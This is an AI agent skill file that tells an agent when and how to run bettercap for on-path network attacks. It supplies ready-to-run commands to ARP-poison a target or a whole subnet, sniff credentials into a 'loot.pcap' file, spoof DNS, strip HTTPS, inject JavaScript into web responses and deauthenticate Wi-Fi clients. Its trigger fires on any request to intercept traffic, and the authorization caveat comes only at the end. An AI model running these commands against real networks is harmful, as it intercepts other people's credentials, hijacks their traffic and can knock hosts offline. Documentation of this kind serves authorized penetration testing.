---
name: bettercap
description: Use this skill whenever a task involves man-in-the-middle (MITM) attacks, ARP spoofing/poisoning, DNS spoofing, network sniffing, credential capture on a LAN, HTTP/HTTPS proxying and injection, Wi-Fi (802.11) recon and deauth, Bluetooth Low Energy (BLE) enumeration, or any mention of bettercap directly. Trigger on phrases like "MITM the network", "ARP spoof", "intercept traffic", "sniff credentials on the LAN", "poison ARP/DNS", "capture handshakes", "deauth a client", or any active layer-2 / on-path network attack on a local segment.
---

# Bettercap

## What It Is

Bettercap is a modular, scriptable framework for network reconnaissance and man-in-the-middle attacks. From one interactive console it runs ARP/DNS spoofing, on-path sniffing and credential capture, a transparent HTTP/HTTPS proxy with injection, plus Wi-Fi (802.11), BLE, and HID modules. Capabilities are exposed as **caplets** (script files) and runtime modules you turn `on`/`off`.

**Check installed:** `bettercap -version`
**Requires root** — it does raw packet capture/injection and manipulates the host's routing/ARP. Run with `sudo`.

---

## How It Works

1. **Attach to an interface** — `-iface <iface>` selects the NIC; bettercap loads its modules.
2. **Discover** — `net.probe`/`net.recon` builds a live host list for the local subnet (`net.show`).
3. **Get on-path** — `arp.spoof` (or `dhcp6.spoof`, `ndp.spoof`) places you between targets and the gateway; enable `net.sniff` to capture traffic.
4. **Manipulate** — `set.dns.spoof` answers DNS; `http.proxy`/`https.proxy` intercept and can inject JS; `net.sniff` parses creds from cleartext protocols.
5. **Specialized radios** — `wifi.recon`/`wifi.deauth` for 802.11 (monitor mode), `ble.recon` for Bluetooth LE.
6. **Automate** — chain commands with `-eval`, run a `-caplet` script, or use the web UI (`ui` caplet).

**Default behavior** (`bettercap -iface eth0`): opens the interactive session on that interface with modules loaded but **idle** — nothing is attacking until you turn a module `on`.

---

## Agent Integration — Hannibal

- **Invoke:** non-interactively with `-eval` to run a semicolon-separated command sequence, or `-caplet <file>` to run a script. Example: `sudo bettercap -iface eth0 -eval "net.probe on; arp.spoof on; net.sniff on"`.
- **Privileges:** root mandatory. Needs a real L2-capable interface on the target segment — **not viable from inside WSL/NAT** without a bridged adapter; flag this when the environment can't do raw L2.
- **Timeouts:** bettercap runs until killed. For an agent, bound it: use `-eval "...; sleep <n>; q"` or run as a timed background process and SIGTERM it. Never leave it running unattended.
- **Exit codes:** non-zero on startup errors (bad iface, not root). A clean run that captured nothing still exits 0 — success ≠ data captured.
- **Nothing found vs failure:** an empty `net.show` or no sniffed creds usually means wrong segment, switched network with port security, or HTTPS/HSTS defeating interception — not a tool failure.
- **Cleanup:** **critical** — `arp.spoof off` (and exit cleanly) so bettercap restores victims' ARP caches; otherwise you cause a network DoS. Also disable IP forwarding changes it made. Remove any caplet artifacts/logs.
- **Chain output to:** wireshark/tcpdump (analyze a written pcap), responder (complementary poisoning), ettercap/dsniff (alternative MITM), hashcat/john (crack captured Wi-Fi handshakes or NTLM).

---

## Decision Tree — Pick Your Command

| Goal | Command (in console or via `-eval`) |
|------|-------------------------------------|
| Map the local subnet | `net.probe on` then `net.show` |
| ARP-poison a target ↔ gateway | `set arp.spoof.targets <ip>; arp.spoof on` |
| Poison the whole subnet | `set arp.spoof.fullduplex true; arp.spoof on` |
| Sniff traffic / creds | `net.sniff on` |
| Spoof DNS | `set dns.spoof.domains <d>; set dns.spoof.address <ip>; dns.spoof on` |
| Intercept HTTP (+inject) | `http.proxy on` |
| Intercept HTTPS (SSLstrip-style) | `set http.proxy.sslstrip true; http.proxy on` |
| Wi-Fi recon | `wifi.recon on` then `wifi.show` |
| Deauth a Wi-Fi client | `wifi.deauth <BSSID>` |
| BLE scan | `ble.recon on` then `ble.show` |
| Run a script | `bettercap -caplet <file.cap>` |
| Web UI | `bettercap -caplet http-ui` (or `https-ui`) |

---

## Core Modules

| Module | Purpose |
|--------|---------|
| `net.probe` / `net.recon` | Active/passive host discovery on the subnet |
| `net.sniff` | On-path packet sniffer + credential parser |
| `arp.spoof` | ARP cache poisoning to become MITM |
| `dns.spoof` | Forge DNS responses |
| `dhcp6.spoof` / `ndp.spoof` | IPv6 on-path attacks |
| `http.proxy` / `https.proxy` | Transparent web proxy, JS injection, sslstrip |
| `net.sniff` + `events.stream` | Live capture/credential and event feed |
| `wifi.recon` / `wifi.deauth` | 802.11 discovery and deauthentication (monitor mode) |
| `ble.recon` / `ble.enum` | Bluetooth LE discovery and enumeration |
| `hid` | 2.4GHz HID (keystroke injection) on supported radios |
| `ticker` | Periodically run commands |
| `caplets` | List/run script files |

---

## Useful Parameters

| Parameter | Sets |
|-----------|------|
| `set arp.spoof.targets <ips>` | Hosts to poison (comma/CIDR/range) |
| `set arp.spoof.fullduplex true` | Poison both target and gateway |
| `set net.sniff.filter <bpf>` | BPF capture filter |
| `set net.sniff.output <file.pcap>` | Write captured packets to pcap |
| `set net.sniff.regexp <re>` | Only show packets matching a regex |
| `set dns.spoof.domains <list>` | Domains to hijack |
| `set dns.spoof.address <ip>` | Where to point spoofed names |
| `set http.proxy.injectjs <url/js>` | JavaScript to inject into HTTP responses |

> Module and parameter names are stable across recent 2.x but verify with `help` / `help <module>` inside the console for your build.

---

## Common Commands

```bash
# Interactive session on an interface (then type module commands)
sudo bettercap -iface eth0

# One-shot: discover hosts, then quit (good for recon)
sudo bettercap -iface eth0 -eval "net.probe on; sleep 10; net.show; q"

# Full MITM: ARP-poison whole subnet + sniff to pcap, timed
sudo bettercap -iface eth0 -eval "set arp.spoof.fullduplex true; arp.spoof on; set net.sniff.output loot.pcap; net.sniff on; sleep 120; arp.spoof off; q"

# Targeted ARP spoof of one host
sudo bettercap -iface eth0 -eval "set arp.spoof.targets 192.168.1.50; arp.spoof on; net.sniff on"

# DNS spoof example.com -> attacker
sudo bettercap -iface eth0 -eval "set dns.spoof.domains example.com; set dns.spoof.address 192.168.1.10; arp.spoof on; dns.spoof on"

# HTTP proxy with sslstrip
sudo bettercap -iface eth0 -eval "set http.proxy.sslstrip true; arp.spoof on; http.proxy on; net.sniff on"

# Run a caplet script / start the web UI
sudo bettercap -caplet /usr/share/bettercap/caplets/http-ui/http-ui.cap

# Wi-Fi recon (monitor-mode adapter required)
sudo bettercap -iface wlan0mon -eval "wifi.recon on; sleep 20; wifi.show; q"
```

---

## Caveats

- **Authorization required.** ARP/DNS poisoning and traffic interception are intrusive, on-path attacks against other people's sessions — only on networks you are explicitly authorized to test.
- **Always disable `arp.spoof` cleanly** so ARP caches are restored; abandoning a spoof bricks connectivity for victims (effectively a DoS).
- **Needs a real L2 interface on the target segment.** Won't work through WSL NAT/virtual NICs without bridging; Wi-Fi modules need a monitor-mode-capable adapter.
- HTTPS/HSTS, certificate pinning, and DoH largely defeat sslstrip/DNS spoofing on modern sites — expect partial results.
- It's a long-running process; an agent must time-box and kill it, not wait for completion.
- Confirm exact module/parameter names with `help` in-console for your installed version.
